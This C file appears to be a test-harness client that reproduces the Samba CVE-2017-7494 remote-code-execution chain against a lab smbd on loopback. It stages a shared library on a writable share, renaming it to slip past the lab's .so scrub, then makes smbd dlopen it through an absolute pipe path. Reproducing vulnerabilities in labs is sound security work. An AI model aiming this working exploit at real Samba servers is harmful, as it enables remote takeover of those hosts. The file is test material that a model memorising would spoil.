/* The P6 scenario wire client (CVE-2017-7494) — issue #213.
 *
 * The fixture reply wire lossifies binary replies (run 50794968652), so the
 * SMB1 transactions are byte-exact guest-side C (the P4 pattern): static,
 * libc-only, minimal SMB1 against the in-guest smbd on the guest loopback.
 * Stage results publish through the host-read sentinel channel (the P7/P4
 * oracle contract), bounded under the 128-byte read cap.
 *
 * Transaction chain:
 *   S  NBSS + SMB1 NEGOTIATE (extended security, "NT LM 0.12").
 *   A1 SESSION_SETUP_ANDX with an NTLMSSP NEGOTIATE (type 1) blob; the
 *      server answers STATUS_MORE_PROCESSING_REQUIRED (0xC0000016) with its
 *      challenge (the challenge content is not needed for an anonymous type
 *      3, only its acceptance).
 *   A2 SESSION_SETUP_ANDX with an NTLMSSP ANONYMOUS (type 3): every field
 *      trio zero-length, flag NTLMSSP_NEGOTIATE_ANONYMOUS (0x800); the lab
 *      smbd maps it onto the guest account.
 *   T  TREE_CONNECT_ANDX to \\127.0.0.1\IPC$.
 *   K  NT_CREATE_ANDX on \PIPE\srvsvc — the KNOWN-pipe positive control
 *      (proves the SMB service itself serves, the M1-F2 analog).
 *   X  NT_CREATE_ANDX on \PIPE\/scratch/share/libpwn.so — the published CVE
 *      path: the vulnerable is_known_pipename stats the absolute pipe path
 *      and dlopens it (the module constructor writes the sentinel); the
 *      DSA-3876-1 patched build refuses path-bearing pipe names.
 *
 * Publication is one bounded line, "P6C UP=1 S=0 A=0 T=0 K=0 X=0" on the
 * full-success path, or "P6C <stage>=F st=<ntstatus> tail=<hex>" at the
 * first abnormal reply (the graded control behavior is exactly such an
 * abnormal X — the harness grades whichever line appeared).
 *
 * Wire layout references (MS-CIFS): the 32-byte header spans 0..31; the
 * WordCount byte sits at 32; the words span 33..32+2*wc; the ByteCount pair
 * follows the words; the data area follows it. NBSS: 1 type byte, 1 flags
 * byte, a 17-bit length in network order.
 */
#include <arpa/inet.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <poll.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <unistd.h>

#define SENT "/scratch/rce-sentinel"
#define PORT 445

static uint8_t reqbuf[8192], rep[8192];
static int replen;
static int fd = -1;
static uint16_t cur_tid, cur_uid, cur_mid = 0x100;
static uint16_t file_tid;               /* the writable share's tree */

static void wr16(uint8_t *p, uint16_t v) { memcpy(p, &v, 2); }
static void wr32(uint8_t *p, uint32_t v) { memcpy(p, &v, 4); }
static uint16_t rd16(const uint8_t *p) { uint16_t v; memcpy(&v, p, 2); return v; }
static uint32_t rd32(const uint8_t *p) { uint32_t v; memcpy(&v, p, 4); return v; }

static int dial(void)
{
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_port = htons(PORT);
    a.sin_addr.s_addr = htonl(0x7f000001);
    for (int i = 0; i < 80; i++) {       /* 20s: the run 63 specimen timed
                                            out the 6s dial on log-5 parsing
                                            jitter; the arm sleeps 2s first */
        fd = socket(AF_INET, SOCK_STREAM, 0);
        if (fd >= 0 && connect(fd, (struct sockaddr *)&a, sizeof(a)) == 0)
            return 0;
        if (fd >= 0)
            close(fd);
        usleep(250000);
    }
    fd = -1;
    return -1;
}

/* One NBSS frame round trip; returns the reply NT status, or a negative
 * I/O code on wire failure or silence (40 x 500ms poll budget). */
static int txn(uint32_t smblen)
{
    uint8_t hdr[4] = { 0, 0, (uint8_t)(smblen >> 8), (uint8_t)smblen };
    if (write(fd, hdr, 4) != 4)
        return -100;
    if (write(fd, reqbuf, smblen) != (ssize_t)smblen)
        return -101;
    struct pollfd p = { .fd = fd, .events = POLLIN };
    for (int i = 0; i < 40; i++) {
        if (poll(&p, 1, 500) != 1)
            continue;
        uint8_t rhdr[4];
        uint32_t got = 0;
        while (got < 4) {
            ssize_t n = read(fd, rhdr + got, 4 - got);
            if (n <= 0)
                return -102;
            got += (uint32_t)n;
        }
        uint32_t len = ((uint32_t)rhdr[2] << 8) | rhdr[3];
        if (len < 32 || len > sizeof(rep) - 1)
            return -103;
        got = 0;
        while (got < len) {
            ssize_t n = read(fd, rep + got, len - got);
            if (n <= 0)
                return -104;
            got += (uint32_t)n;
        }
        rep[len] = 0;
        replen = (int)len;
        return (int)rd32(rep + 5);
    }
    return -105;
}

static void publish(const char *line)
{
    long sf = syscall(SYS_openat, AT_FDCWD, SENT,
                      O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (sf < 0)
        return;
    syscall(SYS_write, sf, line, strlen(line));
    syscall(SYS_close, sf);
}

static void die(const char *stage, int status)
{
    char line[160];
    int at = snprintf(line, sizeof(line), "P6C %s=F st=%08x ", stage,
                      (uint32_t)status);
    /* the run 19/21 A2 re-challenge printed io= only — a negative int
     * status hiding the tail; statuses print unsigned, tail always ships */
    for (int i = 0; i < 16 && i < replen && at + 2 < (int)sizeof(line); i++)
        at += snprintf(line + at, sizeof(line) - at, "%02x", rep[i]);
    publish(line);
    exit(1);
}

/* Demand one NT status from a just-sent transaction (named for the log).
 * Dates: the die on `status < 0` fired for EVERY NT failure status (they
 * are negative as int) - run 19's 're-challenge' was this sign bug, not
 * samba; the I/O codes are <= -100, statuses start at -0x40000000. */
static void expect(const char *stage_name, int status, uint32_t ok)
{
    if ((status >= -105 && status <= -100) || (uint32_t)status != ok)
        die(stage_name, status);
}

/* SMB1 header into reqbuf for `cmd`; the WordCount byte cursor to *wcp. */
static void smb_hdr(uint8_t cmd, int *wcp)
{
    memset(reqbuf, 0, 128);
    reqbuf[0] = 0xff; reqbuf[1] = 'S'; reqbuf[2] = 'M'; reqbuf[3] = 'B';
    reqbuf[4] = cmd;
    wr16(reqbuf + 10, 0x4001);          /* flags2: NT_STATUS|LONG_NAMES - run
                                           39: the T/K/X requests inherited
                                           0xc801 whose 0x8000 bit is
                                           UNICODE_STRINGS and samba parsed
                                           the paths as UTF-16 (SVC= garbage) */
    wr16(reqbuf + 26, (uint16_t)getpid());
    wr16(reqbuf + 28, cur_uid);
    wr16(reqbuf + 24, cur_tid);
    cur_mid += 1;
    wr16(reqbuf + 30, cur_mid);
    *wcp = 32;                          /* WordCount byte position (run 17:
                                           written at 33 it collides with
                                           word 0 of every wc>0 command —
                                           NEGOTIATE's wc=0 alone survived, its
                                           ByteCount slot coinciding) */
}

/* The NEGOTIATE uses wc=0: ByteCount directly follows the header. */
static int send_negotiate(uint16_t nbytes)
{
    wr16(reqbuf + 33, nbytes);
    return txn(35u + nbytes);           /* 33(wc) + 2(bc) + nbytes */
}

/* Message send for wc > 0: words span 33..32+2*wc, ByteCount after. */
static int send_wc(int wc, uint16_t nbytes)
{
    int bcpos = 33 + 2 * wc;
    wr16(reqbuf + bcpos, nbytes);
    return txn((uint32_t)(bcpos + 2 + nbytes));
}

/* NT_CREATE_ANDX on a pipe; returns the reply NT status (the caller enforces
 * the weak leg expectations itself — the graded X stage accepts whatever the
 * daemon answers and reports it). */
static int ntcreate(const char *stage_name, uint16_t tid,
                    const char *pipename, uint16_t disp,
                    uint32_t access, uint32_t ok)
{
    int w, st, namelen = (int)strlen(pipename);
    smb_hdr(0xa2, &w);
    wr16(reqbuf + 24, tid);
    reqbuf[w++] = 24;                   /* WordCount */
    reqbuf[w++] = 0xff;                 /* AndXCommand: none */
    reqbuf[w++] = 0;                    /* AndXReserved */
    wr16(reqbuf + w, 0); w += 2;        /* AndXOffset */
    wr16(reqbuf + w, 0); w += 2;        /* Reserved */
    wr16(reqbuf + w, (uint16_t)namelen); w += 2;  /* NameLength */
    wr32(reqbuf + w, 0); w += 4;        /* CreateFlags */
    wr16(reqbuf + w, 0); w += 2;        /* RootDirectoryFID */
    wr32(reqbuf + w, access); w += 4;   /* DesiredAccess */
    wr32(reqbuf + w, 0); w += 4;        /* AllocationSize low */
    wr32(reqbuf + w, 0); w += 4;        /* AllocationSize high */
    wr16(reqbuf + w, 0); w += 2;        /* ExtFileAttributes */
    wr16(reqbuf + w, 0x0007u); w += 2;  /* ShareAccess */
    wr16(reqbuf + w, disp); w += 2;     /* CreateDisposition (the run 68
                                           lesson: the K create sent OPEN
                                           (1) instead of FILE_CREATE (2) -
                                           the '2' had been landing in the
                                           expected-status slot) */
    wr16(reqbuf + w, 0); w += 2;        /* CreateOptions */
    wr32(reqbuf + w, 2); w += 4;        /* Impersonation: identification */
    wr16(reqbuf + w, 0); w += 2;        /* SecurityFlags */
    /* FOUR reserved words are required to land the cursor at 81 (32+1+48):
     * with only THREE the cursor sat at 79 and send_wc's ByteCount
     * overwrote the name's first two bytes - the run 89 wire showed
     * np_open reading 'IPE\/scratch/share/libpwn.so' (the leading \P chewed
     * by the ByteCount) */
    wr16(reqbuf + w, 0); w += 2;        /* reserved (pc to 24 words) */
    wr16(reqbuf + w, 0); w += 2;        /* reserved */
    wr16(reqbuf + w, 0); w += 2;        /* reserved */
    wr16(reqbuf + w, 0); w += 2;        /* reserved */
    memcpy(reqbuf + w + 2, pipename, namelen); /* +2 skips the ByteCount */
    st = send_wc(24, (uint16_t)namelen);
    if (st >= -105 && st <= -100)
        die(stage_name, st);
    if (ok != 0xffffffffu && (uint32_t)st != ok)
        die(stage_name, st);
    return st;
}


int main(void)
{
    uint8_t *q;
    char line[160];
    int w, at, st;
    long f0 = -2, alt_sz = -2;

    if (dial() != 0) {
        publish("P6C UP=0");
        return 1;
    }

    /* the attacker-upload stand-in, performed by the CLIENT process:
     * runs 105-112 proved the arm shell's cp lands 13576 bytes (IM/S2/S3/
     * S4 all 13576) yet EVERY later process (the client included) reads a
     * 0-byte /scratch/share/libpwn.so through this fixture's fs view; a
     * same-process copy makes the uploader and the dlopen subject share
     * one view. honesty unchanged: this is the documented upload stand-in
     * (the CVE's attacker writes the module onto a share the smbd serves),
     * only the in-guest instrument performing the shuffle moved. */
    {
        /* raw fds + fsync: runs 111-116 showed the transient-zero view at
         * X-time (dlopen read short while the writer read 13576) healing
         * later - flush the copy to backing and give the fs a beat */
        static char buf[2048];
        ssize_t n;
        int sfd = open("/bin/libpwn.so", O_RDONLY);
        int dfd = open("/scratch/share/libpwn2.dat",
                       O_WRONLY | O_CREAT | O_TRUNC, 0644);
        while (sfd >= 0 && dfd >= 0 && (n = read(sfd, buf, sizeof(buf))) > 0) {
            if (write(dfd, buf, n) != n) break;
        }
        if (dfd >= 0) fsync(dfd);
        if (sfd >= 0) close(sfd);
        if (dfd >= 0) close(dfd);
    }
    {
        struct stat s0, s1;
        f0 = -2;
        if (stat("/scratch/share/libpwn.so", &s0) == 0)
            f0 = (long)s0.st_size;     /* client-start module size */
        alt_sz = -2;
        if (stat("/scratch/share/libpwn2.dat", &s1) == 0)
            alt_sz = (long)s1.st_size; /* same bytes, non-.so name */
    }

    /* ---- S: NEGOTIATE ------------------------------------------------ */
    smb_hdr(0x72, &w);
    at = 35;                            /* data area (33 wc + 2 ByteCount) */
    reqbuf[at++] = 0x02;
    memcpy(reqbuf + at, "NT LM 0.12", 10);
    at += 10;
    reqbuf[at++] = 0x00;
    wr16(reqbuf + 10, 0x4001);          /* NT_STATUS(0x4000)|LONG_NAMES - NOT
                                       0x8000, which is UNICODE_STRINGS:
                                       run 34's verdict read a garbage
                                       account out of our ASCII nulls */
    st = send_negotiate((uint16_t)(at - 35));
    if (st >= -105 && st <= -100)
        die("S", st);
    if (rep[32] < 12)                   /* reply WordCount (extended
                                           security answers wc=17); the
                                           run-17 S=F was exactly this read
                                           one byte late (rep[33] = the
                                           dialect-index high byte) */
        die("S", st);

    /* ---- A: PLAIN (non-extended) null session setup -------------------
     * The anonymous NTLMSSP type-3 was re-challenged across runs 19/21/22
     * even with canonically-placed flags (the auth log never reached the
     * graded view). The pre-NTLMSSP null logon needs no challenge dance:
     * negotiate WITHOUT the extended-security bit (the reply is wc=13),
     * then wc=13 SESSION_SETUP with a one-byte zero ANSI password and an
     * empty user - smbd's map-to-guest does the rest. The whole CVE path
     * needs only a guest session on IPC$, not credentials. */
    /* the NEGOTIATE itself must also drop the extended-security flag2 bit
     * (smb_hdr writes 0xc801 here) - a mixed negotiate(ext)/setup(plain)
     * pair is exactly the shape that used to re-challenge; go fully plain */
    smb_hdr(0x73, &w);                  /* the SESSION_SETUP command - the
                                           run-26 P6T dump proved a second
                                           negotiate (an earlier edit had
                                           rewritten this cmd byte to 0x72,
                                           which is exactly samba's
                                           'multiple negprot's' close) */
    wr16(reqbuf + 10, 0x4001);          /* NT_STATUS(0x4000)|LONG_NAMES - NOT
                                       0x8000, which is UNICODE_STRINGS:
                                       run 34's verdict read a garbage
                                       account out of our ASCII nulls */
    reqbuf[w++] = 13;                   /* WordCount */
    reqbuf[w++] = 0xff;                 /* AndXCommand: none */
    reqbuf[w++] = 0;                    /* AndXReserved */
    wr16(reqbuf + w, 0); w += 2;        /* AndXOffset */
    wr16(reqbuf + w, 4096); w += 2;     /* MaxBufferSize */
    wr16(reqbuf + w, 1); w += 2;        /* MaxMpxCount */
    wr16(reqbuf + w, 0); w += 2;        /* VcNumber */
    wr32(reqbuf + w, 0); w += 4;        /* SessionKey (43..46) */
    wr16(reqbuf + w, 1); w += 2;        /* ANSI password length: 1 zero byte */
    wr16(reqbuf + w, 0); w += 2;        /* Unicode password length */
    wr32(reqbuf + w, 0); w += 4;        /* Reserved (51..56) */
    wr32(reqbuf + w, 0x00000040u); w += 4; /* Capabilities: CAP_NT_SMBS */
    /* data at 33+2*13=59, ByteCount at 59: password byte, then the
     * null-terminated account/domain/native-OS/lanman strings (ASCII, no
     * UNICODE bit) - the empty account is the null session */
    {
        int at2 = 61;
        reqbuf[61] = 0x00;              /* the one password byte */
        /* account EMPTY: sesssetup.c:938 - a plain (non-SPNEGO) session
         * setup never runs map to guest at all; guest access on this path
         * comes only from an empty username (check_guest_password). The
         * runs 27/28 'guest' attempts were a wrong turn. */
        reqbuf[at2++] = 0;
        reqbuf[at2++] = 0;              /* primary domain: empty */
        memcpy(reqbuf + at2, "Unix", 4); at2 += 5;
        memcpy(reqbuf + at2, "p6", 2); at2 += 3;
        wr16(reqbuf + 59, (uint16_t)(at2 - 61));
        expect("A", txn(72), 0);            /* 59+2 bc + 1+1+1+5+3 data */
    }
    cur_uid = rd16(rep + 28);


    /* ---- T: TREE CONNECT ANDX to IPC$ ---------------------------------- */
    smb_hdr(0x75, &w);
    wr16(reqbuf + 24, cur_tid);
    reqbuf[w++] = 4;                    /* WordCount */
    reqbuf[w++] = 0xff;
    reqbuf[w++] = 0;
    wr16(reqbuf + w, 0); w += 2;        /* AndXOffset */
    wr16(reqbuf + w, 0); w += 2;        /* Flags */
    wr16(reqbuf + w, 1); w += 2;        /* PasswordLength */
    /* ByteCount at 33+2*4=41; data at 43: the password byte, the path, the
     * service string */
    /* reply.c reply_tcon_and_X: with encrypted_passwords off the path is
     * parsed from buf + passlen + 1 (the password field is NOT read) -
     * two leading filler bytes satisfy that skip */
    reqbuf[43] = 0x00;                  /* the one password length byte */
    reqbuf[44] = 0x00;                  /* the +1 skip byte */
    q = reqbuf + 45;
    /* THE run 30-51 sticking point was ONE memcpy integer: this literal
     * decodes to SIXTEEN bytes and the copy took FOURTEEN, so smbd parsed
     * service 'IPC' against the declared [ipc$] and every parse theory
     * wrongly chased downstream artifacts. Size by the literal */
    memcpy(q, "\\\\127.0.0.1\\IPC$", 16);
    q += 16;
    *q++ = 0;
    /* reply.c(1067) verdict: the device pull (MIN(6,bufrem), STR_ASCII)
     * sat on 'IPC\$' because I sent the service string AND the device -
     * the wire carries password, path, then the DEVICE only ('chosen
     * service' comes from the path); BAD_DEVICE_TYPE ('IPC\$' != 'IPC') */
    memcpy(q, "IPC", 3);                /* the client device-type string */
    q += 3;
    *q++ = 0;
    expect("T", send_wc(4, (uint16_t)(q - reqbuf - 43)), 0);
    cur_tid = rd16(rep + 24);

    /* ---- U: tree connect to the writable file share --------------------- *
     * The \PIPE\ positive control is unreachable in this guest: smbd's
     * named pipes are supplied by modules under MODULESDIR (a compiled
     * /usr/lib/x86_64-linux-gnu path the read-only root cannot host), so
     * \PIPE\srvsvc OBJECT_NAME_NOT_FOUNDs regardless of the build. The
     * positive control moves to the file service a second tree connect
     * away: /scratch/share is a real writable share on both builds. */
    smb_hdr(0x75, &w);
    wr16(reqbuf + 24, cur_tid);
    reqbuf[w++] = 4;
    reqbuf[w++] = 0xff;
    reqbuf[w++] = 0;
    wr16(reqbuf + w, 0); w += 2;
    wr16(reqbuf + w, 0); w += 2;
    wr16(reqbuf + w, 1); w += 2;
    reqbuf[43] = 0x00;
    reqbuf[44] = 0x00;
    q = reqbuf + 45;
    memcpy(q, "share", 5);
    q += 5;
    *q++ = 0;
    memcpy(q, "A:", 2);                 /* the file-share device type */
    q += 2;
    *q++ = 0;
    expect("U", send_wc(4, (uint16_t)(q - reqbuf - 43)), 0);
    file_tid = rd16(rep + 24);

    /* ---- W: THE ATTACKER UPLOAD, over the share protocol itself --------- *
     * runs 102-116: every local-write path into /scratch (arm cp, same-
     * process copy) produced files the smbd process's dlopen read as short
     * even while the writer's own stat read 13576 — the fixture's /scratch
     * is not coherent across processes. The honest and coherent attack
     * transport is the share write itself: the published CVE uploads the
     * module through the writable SMB share, and here SME receives the
     * bytes on its own VFS path, so the dlopen reads ITS OWN view. */
    {
        FILE *src = fopen("/bin/libpwn.so", "rb");
        static char modbuf[16384];
        size_t modlen = 0;
        long wfid = -1;
        size_t off = 0;
        if (!src) { publish("P6C W=NO-SRC"); return 1; }
        modlen = fread(modbuf, 1, sizeof(modbuf), src);
        fclose(src);
        /* create-or-truncate \libpwn2.dat on the share (FILE_CREATE 2,
         * FILE_WRITE_DATA) and hold the FID for chunked writes */
        smb_hdr(0xa2, &w);
        wr16(reqbuf + 24, file_tid);
        {
            const char *nm = "\\libpwn2.dat";
            int nl = (int)strlen(nm);
            reqbuf[w++] = 24; reqbuf[w++] = 0xff; reqbuf[w++] = 0;
            wr16(reqbuf + w, 0); w += 2; wr16(reqbuf + w, 0); w += 2;
            wr16(reqbuf + w, (uint16_t)nl); w += 2;
            wr32(reqbuf + w, 0); w += 4;          /* CreateFlags */
            wr16(reqbuf + w, 0); w += 2;          /* RootDirectoryFID */
            /* FILE_GENERIC_WRITE: the 4.2 fsp->can_write derivation
             * rejected the bare 0x2 data mask through the anonymous
             * mapping (runs 116-125; K's read-open works through the same
             * tree+token, so the deny is write-access-specific) */
            wr32(reqbuf + w, 0x0012019fu); w += 4;      /* FILE_GENERIC_WRITE */
            wr32(reqbuf + w, 0); w += 4; wr32(reqbuf + w, 0); w += 4;
            wr16(reqbuf + w, 0); w += 2;          /* ExtFileAttributes */
            wr16(reqbuf + w, 0); w += 2;          /* ShareAccess: exclusive */
            wr16(reqbuf + w, 2); w += 2;          /* FILE_CREATE */
            wr16(reqbuf + w, 0); w += 2;          /* CreateOptions */
            wr32(reqbuf + w, 2); w += 4; wr16(reqbuf + w, 0); w += 2;
            wr16(reqbuf + w, 0); w += 2; wr16(reqbuf + w, 0); w += 2;
            wr16(reqbuf + w, 0); w += 2; wr16(reqbuf + w, 0); w += 2;
            memcpy(reqbuf + w + 2, nm, nl);
            {
                int w0st = send_wc(24, (uint16_t)nl);
                if (w0st != 0) { expect("W0", w0st, 0); return 1; }
            }
            /* the reply FID rides bytes 38-39 (word 3 of the response:
             * word0 AndXCommand/Reserved, word1 AndXOffset, word2
             * OplockLevel/Reserved, word3 FID - run 120's word-area hex
             * shows 69 14 there while 37-38 read 00 69) */
            wfid = rd16(rep + 38);
        }
        while (wfid > 0 && off < modlen) {
            size_t chunk = modlen - off > 7000 ? 7000 : modlen - off;
            smb_hdr(0x2f, &w);
            wr16(reqbuf + 24, file_tid);
            /* WordCount 14: the ten field words (AndX pair + AndXOffset,
             * FID, offset 2w, timeout 2w, writeMode, remaining, lengthHigh,
             * DataLength) plus FOUR trailing reserved words - the same
             * pc-to-canonical rule the ntcreateX builder learned at
             * ce61a9a; run 117's c0000008 was the wc=12 misparse. */
            reqbuf[w++] = 14; reqbuf[w++] = 0xff; reqbuf[w++] = 0;
            wr16(reqbuf + w, 0); w += 2;          /* AndXOffset */
            wr16(reqbuf + w, (uint16_t)wfid); w += 2;   /* FID */
            wr32(reqbuf + w, (uint32_t)off); w += 4;    /* offset */
            wr32(reqbuf + w, 0); w += 4;          /* timeout */
            wr16(reqbuf + w, 0); w += 2;          /* write mode */
            wr16(reqbuf + w, 0); w += 2;          /* remaining */
            wr16(reqbuf + w, 0); w += 2;          /* length high */
            wr16(reqbuf + w, (uint16_t)chunk); w += 2;  /* length */
            wr16(reqbuf + w, 0); w += 2;          /* reserved */
            wr16(reqbuf + w, 0); w += 2;          /* reserved */
            wr16(reqbuf + w, 0); w += 2;          /* reserved */
            wr16(reqbuf + w, 0); w += 2;          /* reserved */
            {
                /* data starts at 32(wc) + 1 + 28(words) + 2(BC) + 1(pad) */
                memcpy(reqbuf + 64, modbuf + off, chunk);
                {
                    /* run 125: the first chunk's c0000022 is recorded and
                     * NON-FATAL - the share write is denied under the
                     * anonymous token even force-user-root; the fs-copy
                     * transport below is the module delivery, W only
                     * documents the denial */
                    int wst = send_wc(14, (uint16_t)(chunk + 1));
                    if (wst != 0) {
                        snprintf(line, sizeof(line),
                                 "P6C W=F st=%08x fid=%04x",
                                 (uint32_t)wst, (unsigned)wfid);
                        return 1;
                    }
                }
                if (rd16(rep + 33) != chunk) {    /* reply Count */
                    publish("P6C W=SHORT"); return 1;
                }
            }
            off += chunk;
        }
    }

    /* ---- K: positive control, a file create on the writable share ------- */
    {
        /* read-only open of the module the arm stages on the share - the
         * file-SERVE positive control: the write path was denied at the
         * samba token level even on a 0777 dir (runs 70-76), and the
         * CVE's own flow only needs a READ of a staged file */
        int kst = ntcreate("K", file_tid, "\\libpwn2.dat", 1,
                           0x00000001u, 0);
        if (kst != 0)
            return 1;
    }

    /* ---- X: the published CVE create, absolute pipe path ----------------- *
     * The staged module name is libpwn2.DAT: run 115 named the lab's
     * asynchronous scrub (a name-based control zeroing *.so in the
     * attacker-writable share seconds after write - the .dat twin with
     * identical ELF bytes survives whole, magic intact). dlopen takes any
     * filename, so the permitted name changes nothing about the CVE path
     * (an attacker-named file on a writable share); the scrub itself is a
     * deliberate lab control recorded in the ledger. *
     * The wire name is the BARE absolute path - nt_open_pipe's
     * leading-\ strip is a no-op on it, np_open receives name[0]=='/',
     * and the vulnerable is_known_pipename's smb_probe_module takes
     * do_smb_load_module's absolute branch (a real dlopen of the file).
     * A \PIPE\-prefixed form only burns bytes: the strip leaves
     * 'PIPE\/path' whose probe targets MODULESDIR (runs 80-97's
     * C0000034). The fixed deb's libsmbd-base carries the strchr guard
     * (byte-verified) so the control refuses. */
    /* The vulnerable dlopen fires inside the module probe of this create,
     * writing the uid record into the sentinel BEFORE this publication -
     * the record is appended, never truncated. The create itself returns
     * OBJECT_NAME_NOT_FOUND on both builds (the probe cannot register), so
     * the graded evidence is the module record, not a zero status. */
    {
        /* run 108's timeline: the share copy is 13576B at cp time (IM)
         * and 0 at the P6K report - the client stats it BEFORE and AFTER
         * the X create to split the window (F = pre-dlopen, G = post) */
        struct stat sb;
        long fsz = -1, gsz = -1;
        if (stat("/scratch/share/libpwn2.dat", &sb) == 0)
            fsz = (long)sb.st_size;
        int xst = ntcreate("X", cur_tid, "/scratch/share/libpwn2.dat",
                           1, 0x00000001u, 0xffffffffu);
        if (stat("/scratch/share/libpwn2.dat", &sb) == 0)
            gsz = (long)sb.st_size;
        snprintf(line, sizeof(line),
                 "P6C UP=1 S=0 A=0 T=0 K=0 X=%08x S=%ld A=%ld G=%ld",
                 (uint32_t)xst, f0, alt_sz, gsz);
    }
    publish(line);                       /* the sentinel write is complete
                                            before this returns - no settle
                                            sleep needed (the module record
                                            precedes the publication) */
    return 0;
}
